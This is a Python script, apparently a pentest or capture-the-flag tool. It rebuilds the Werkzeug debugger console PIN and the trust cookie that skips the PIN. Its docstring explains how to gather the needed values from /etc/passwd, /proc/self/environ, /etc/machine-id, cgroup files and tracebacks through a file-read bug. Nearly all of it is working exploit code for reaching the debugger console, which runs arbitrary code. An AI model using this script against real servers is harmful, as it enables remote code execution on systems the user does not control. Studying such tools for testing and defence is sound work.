"""Compute the Werkzeug debugger PIN and its trust cookie.

With a file read (LFI/SSRF) you can rebuild the console PIN from public and
"private" machine values. Gather:
  user        - user running the app (/proc/self/environ, /etc/passwd)
  app_path    - absolute path of flask/app.py (from an error page traceback)
  mac         - /sys/class/net/<iface>/address
  machine_id  - /etc/machine-id (or /proc/sys/kernel/random/boot_id) plus
                the part after the last '/' of the first line of /proc/self/cgroup
Recent Werkzeug uses sha1; very old versions used md5 (pass algo="md5").
The trust cookie lets you use /console without typing the PIN.
"""
import hashlib
import time
from itertools import chain


def pin_and_cookie(user, app_path, mac, machine_id,
                   modname="flask.app", appname="Flask", algo="sha1"):
    public = [user, modname, appname, app_path]
    private = [str(int(mac.replace(":", ""), 16)), machine_id]
    h = hashlib.new(algo)
    for bit in chain(public, private):
        if bit:
            h.update(bit.encode() if isinstance(bit, str) else bit)
    h.update(b"cookiesalt")
    cookie_name = f"__wzd{h.hexdigest()[:20]}"
    h.update(b"pinsalt")
    num = f"{int(h.hexdigest(), 16):09d}"[:9]
    for size in (5, 4, 3):
        if len(num) % size == 0:
            pin = "-".join(num[i:i + size].rjust(size, "0") for i in range(0, len(num), size))
            break
    else:
        pin = num
    pin_hash = hashlib.sha1(f"{pin} added salt".encode("utf-8", "replace")).hexdigest()[:12]
    cookie_value = f"{int(time.time())}|{pin_hash}"
    return pin, cookie_name, cookie_value


def machine_id_from(machine_id_file: str, cgroup_first_line: str) -> str:
    return machine_id_file.strip() + cgroup_first_line.strip().rpartition("/")[2]


if __name__ == "__main__":
    print(pin_and_cookie("app", "/usr/local/lib/python3.12/site-packages/flask/app.py",
                         "02:42:ac:11:00:02", "d4e5f6a7b8c94d0e9f1a2b3c4d5e6f70"))
